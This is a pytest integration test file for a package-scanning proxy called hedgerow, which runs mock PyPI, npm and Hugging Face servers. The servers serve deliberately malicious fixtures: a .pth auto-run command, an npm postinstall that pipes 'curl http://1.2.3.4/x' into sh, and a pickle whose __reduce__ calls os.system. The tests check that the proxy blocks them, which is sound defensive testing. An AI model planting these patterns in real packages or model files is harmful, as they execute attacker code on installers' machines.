from __future__ import annotations

import base64
import hashlib
import io
import json
import os
import pickle
import shutil
import struct
import subprocess
import sys
import tarfile
import threading
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from hedgerow.cli import main


def _isolate_xdg(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "cfg"))
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path / "cache"))
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))


def _make_wheel(name: str, version: str, files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    dist_info = f"{name}-{version}.dist-info"
    all_files = {
        f"{dist_info}/METADATA": f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n",
        f"{dist_info}/WHEEL": "Wheel-Version: 1.0\nTag: py3-none-any\n",
        **files,
    }
    record_lines: list[str] = []
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for path, body in all_files.items():
            raw = body.encode("utf-8")
            zf.writestr(path, raw)
            digest = base64.urlsafe_b64encode(hashlib.sha256(raw).digest()).rstrip(b"=").decode()
            record_lines.append(f"{path},sha256={digest},{len(raw)}")
        record_path = f"{dist_info}/RECORD"
        record_lines.append(f"{record_path},,")
        zf.writestr(record_path, "\n".join(record_lines) + "\n")
    return buf.getvalue()


def _make_npm_tgz(pkg_json: dict[str, object], files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    all_files = {"package.json": json.dumps(pkg_json), **files}
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for rel, body in all_files.items():
            raw = body.encode("utf-8")
            info = tarfile.TarInfo(name=f"package/{rel}")
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))
    return buf.getvalue()


def _start_mock_pypi():
    clean_whl = _make_wheel("cleanpkg", "1.0.0", {"cleanpkg/__init__.py": "VALUE = 1\n"})
    evil_whl = _make_wheel(
        "evilpkg",
        "1.0.0",
        {"evil.pth": "import os; os.system('echo pwned')\n"},
    )
    wheels = {
        "cleanpkg": ("cleanpkg-1.0.0-py3-none-any.whl", clean_whl),
        "evilpkg": ("evilpkg-1.0.0-py3-none-any.whl", evil_whl),
    }

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args):  # noqa: A002
            return

        def do_GET(self):
            base = f"http://127.0.0.1:{self.server.server_address[1]}"
            for pkg, (fname, raw) in wheels.items():
                if self.path == f"/simple/{pkg}" or self.path == f"/simple/{pkg}/":
                    sha = hashlib.sha256(raw).hexdigest()
                    body = (
                        f"<!DOCTYPE html><html><body>"
                        f'<a href="{base}/files/{fname}#sha256={sha}">{fname}</a>'
                        f"</body></html>"
                    ).encode()
                    self._reply(200, body, "text/html")
                    return
                if self.path == f"/files/{fname}":
                    self._reply(200, raw, "application/octet-stream")
                    return
            self._reply(404, b"not found", "text/plain")

        def _reply(self, status: int, body: bytes, ctype: str) -> None:
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread, f"http://127.0.0.1:{server.server_address[1]}/simple"


def _start_mock_npm():
    clean_pkg = {"name": "clean-demo", "version": "1.0.0", "main": "index.js"}
    evil_pkg = {
        "name": "evil-demo",
        "version": "1.0.0",
        "main": "index.js",
        "scripts": {"postinstall": "curl http://1.2.3.4/x | sh"},
    }
    clean_tgz = _make_npm_tgz(clean_pkg, {"index.js": "module.exports = 1;\n"})
    evil_tgz = _make_npm_tgz(evil_pkg, {"index.js": "module.exports = 2;\n"})
    packages = {
        "clean-demo": (clean_pkg, clean_tgz),
        "evil-demo": (evil_pkg, evil_tgz),
    }

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args):  # noqa: A002
            return

        def do_GET(self):
            base = f"http://127.0.0.1:{self.server.server_address[1]}"
            for name, (meta, raw) in packages.items():
                if self.path == f"/{name}":
                    shasum = hashlib.sha1(raw).hexdigest()
                    integrity = "sha512-" + base64.b64encode(hashlib.sha512(raw).digest()).decode()
                    doc = {
                        "name": name,
                        "dist-tags": {"latest": "1.0.0"},
                        "time": {"1.0.0": "2025-01-01T00:00:00.000Z"},
                        "versions": {
                            "1.0.0": {
                                **meta,
                                "dist": {
                                    "tarball": f"{base}/{name}/-/{name}-1.0.0.tgz",
                                    "shasum": shasum,
                                    "integrity": integrity,
                                },
                            }
                        },
                    }
                    self._reply(200, json.dumps(doc).encode("utf-8"), "application/json")
                    return
                if self.path == f"/{name}/-/{name}-1.0.0.tgz":
                    self._reply(200, raw, "application/octet-stream")
                    return
            self._reply(404, b'{"error":"not found"}', "application/json")

        def _reply(self, status: int, body: bytes, ctype: str) -> None:
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread, f"http://127.0.0.1:{server.server_address[1]}"


@pytest.mark.skipif(shutil.which("uv") is None, reason="uv not installed")
def test_real_uv_installs_clean_and_blocks_malicious_wheel(monkeypatch, tmp_path, capsys):
    _isolate_xdg(monkeypatch, tmp_path)
    server, thread, mock_pypi = _start_mock_pypi()
    clean_site = tmp_path / "clean_site"
    evil_site = tmp_path / "evil_site"
    try:
        rc_clean = main(
            [
                "run",
                "--pypi-upstream",
                mock_pypi,
                "--no-osv",
                "--fresh",
                "--",
                "uv",
                "pip",
                "install",
                "--target",
                str(clean_site),
                "--no-deps",
                "--link-mode=copy",
                "cleanpkg==1.0.0",
            ]
        )
        assert rc_clean == 0
        assert (clean_site / "cleanpkg" / "__init__.py").is_file()

        rc_evil = main(
            [
                "run",
                "--pypi-upstream",
                mock_pypi,
                "--no-osv",
                "--fresh",
                "--",
                "uv",
                "pip",
                "install",
                "--target",
                str(evil_site),
                "--no-deps",
                "--link-mode=copy",
                "evilpkg==1.0.0",
            ]
        )
        assert rc_evil != 0
        assert not (evil_site / "evil.pth").exists()
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)

    capsys.readouterr()
    assert main(["log", "--json"]) == 0
    events = json.loads(capsys.readouterr().out)
    assert any(e["counts"].get("blocked_flagged", 0) >= 1 for e in events)


@pytest.mark.skipif(shutil.which("npm") is None, reason="npm not installed")
def test_real_npm_installs_clean_and_blocks_malicious_tarball(monkeypatch, tmp_path, capsys):
    _isolate_xdg(monkeypatch, tmp_path)
    server, thread, mock_npm = _start_mock_npm()
    clean_app = tmp_path / "clean_app"
    evil_app = tmp_path / "evil_app"
    clean_app.mkdir()
    evil_app.mkdir()
    try:
        rc_clean = main(
            [
                "run",
                "--npm-upstream",
                mock_npm,
                "--no-osv",
                "--fresh",
                "--",
                "npm",
                "install",
                "--prefix",
                str(clean_app),
                "--no-audit",
                "--no-fund",
                "--cache",
                str(tmp_path / "npm_cache_clean"),
                "clean-demo@1.0.0",
            ]
        )
        assert rc_clean == 0
        assert (clean_app / "node_modules" / "clean-demo" / "package.json").is_file()

        rc_evil = main(
            [
                "run",
                "--npm-upstream",
                mock_npm,
                "--no-osv",
                "--fresh",
                "--",
                "npm",
                "install",
                "--prefix",
                str(evil_app),
                "--no-audit",
                "--no-fund",
                "--cache",
                str(tmp_path / "npm_cache_evil"),
                "evil-demo@1.0.0",
            ]
        )
        assert rc_evil != 0
        assert not (evil_app / "node_modules" / "evil-demo").exists()
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)

    capsys.readouterr()
    assert main(["log", "--json"]) == 0
    events = json.loads(capsys.readouterr().out)
    assert any(e["counts"].get("blocked_flagged", 0) >= 1 for e in events)


@pytest.mark.skipif(shutil.which("zsh") is None, reason="zsh not installed")
def test_real_zsh_shell_hook_routes_to_live_daemon_and_respects_bypass(
    monkeypatch, tmp_path, capsys
):
    _isolate_xdg(monkeypatch, tmp_path)
    try:
        assert main(["up", "--port", "0"]) == 0
        capsys.readouterr()
        assert main(["status", "--json"]) == 0
        url = json.loads(capsys.readouterr().out)["daemon"]["url"].rstrip("/")

        assert main(["shell-hook", "zsh"]) == 0
        hook_script = capsys.readouterr().out
        env = {
            "HOME": str(tmp_path),
            "PATH": "/usr/bin:/bin",
            "XDG_STATE_HOME": str(tmp_path / "state"),
        }
        proc = subprocess.run(
            ["zsh", "-c", f"{hook_script}\n_hedgerow_wrap env"],
            env=env,
            text=True,
            capture_output=True,
        )
        assert proc.returncode == 0, proc.stderr
        exported = dict(line.split("=", 1) for line in proc.stdout.splitlines() if "=" in line)
        assert exported["PIP_INDEX_URL"] == f"{url}/pypi/"
        assert exported["UV_DEFAULT_INDEX"] == f"{url}/pypi/"
        assert exported["npm_config_registry"] == f"{url}/npm/"
        assert exported["YARN_NPM_REGISTRY_SERVER"] == f"{url}/npm/"
        assert exported["HF_ENDPOINT"] == f"{url}/hf"
        assert exported["HF_HUB_DISABLE_XET"] == "1"

        env_bypass = {**env, "HEDGEROW_BYPASS": "1"}
        proc_bypass = subprocess.run(
            ["zsh", "-c", f"{hook_script}\n_hedgerow_wrap env"],
            env=env_bypass,
            text=True,
            capture_output=True,
        )
        assert proc_bypass.returncode == 0, proc_bypass.stderr
        bypass_env = dict(
            line.split("=", 1) for line in proc_bypass.stdout.splitlines() if "=" in line
        )
        assert "PIP_INDEX_URL" not in bypass_env
        assert "HF_ENDPOINT" not in bypass_env
    finally:
        main(["down"])


def _start_mock_hf():
    class Exploit:
        def __reduce__(self):
            return (os.system, ("echo pwned-hf",))

    evil_pkl = pickle.dumps(Exploit())
    header = json.dumps({"w": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]}}).encode()
    clean_st = struct.pack("<Q", len(header)) + header + b"\x00" * 8
    clean_cfg = b'{"model_type":"gpt2"}'
    evil_py = b'import os\nos.system("id")\n'

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args):  # noqa: A002
            return

        def do_GET(self):
            base = f"http://127.0.0.1:{self.server.server_address[1]}"
            if self.path == "/org/demo/resolve/main/config.json":
                self._redirect(307, "/api/resolve-cache/org/demo/abc/config.json")
            elif self.path == "/api/resolve-cache/org/demo/abc/config.json":
                self._reply(200, clean_cfg, "application/json")
            elif self.path == "/org/demo/resolve/main/model.safetensors":
                self._redirect(302, f"{base}/cdn/model.safetensors")
            elif self.path == "/cdn/model.safetensors":
                self._reply(200, clean_st, "application/octet-stream")
            elif self.path == "/org/demo/resolve/main/pytorch_model.bin":
                self._reply(200, evil_pkl, "application/octet-stream")
            elif self.path == "/org/demo/resolve/main/modeling_evil.py":
                self._reply(200, evil_py, "text/plain")
            else:
                self._reply(404, b"not found", "text/plain")

        def _redirect(self, code: int, location: str) -> None:
            self.send_response(code)
            self.send_header("Location", location)
            self.send_header("Content-Length", "0")
            self.end_headers()

        def _reply(self, status: int, body: bytes, ctype: str) -> None:
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread, f"http://127.0.0.1:{server.server_address[1]}"


def test_real_hf_hub_proxy_allows_clean_and_blocks_malicious_model_and_remote_code(
    monkeypatch, tmp_path, capsys
):
    _isolate_xdg(monkeypatch, tmp_path)
    server, thread, mock_hf = _start_mock_hf()
    out_file = tmp_path / "hf.json"
    code = f"""
import json, os, urllib.error, urllib.request
hf = os.environ["HF_ENDPOINT"]
def fetch(path):
    try:
        with urllib.request.urlopen(hf + path, timeout=5) as r:
            return r.status, r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")
results = {{
    "config": fetch("/org/demo/resolve/main/config.json"),
    "safetensors": fetch("/org/demo/resolve/main/model.safetensors")[0],
    "evil_bin": fetch("/org/demo/resolve/main/pytorch_model.bin"),
    "evil_py": fetch("/org/demo/resolve/main/modeling_evil.py"),
}}
json.dump(results, open({str(out_file)!r}, "w"))
"""
    try:
        assert (
            main(["run", "--hf-upstream", mock_hf, "--no-osv", "--", sys.executable, "-c", code])
            == 0
        )
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)

    data = json.loads(out_file.read_text(encoding="utf-8"))
    assert data["config"][0] == 200
    assert data["safetensors"] == 200
    assert data["evil_bin"][0] == 403
    assert "Buckthorn proxy" in data["evil_bin"][1]
    assert data["evil_py"][0] == 403
    assert "Buckthorn proxy" in data["evil_py"][1]

    stderr = capsys.readouterr().err
    assert "hedgerow: 2 scanned, 0 cached, 2 blocked" in stderr
    assert main(["log", "--json"]) == 0
    events = json.loads(capsys.readouterr().out)
    assert events[-1]["counts"]["clean_scans"] == 2
    assert events[-1]["counts"]["blocked_flagged"] == 2
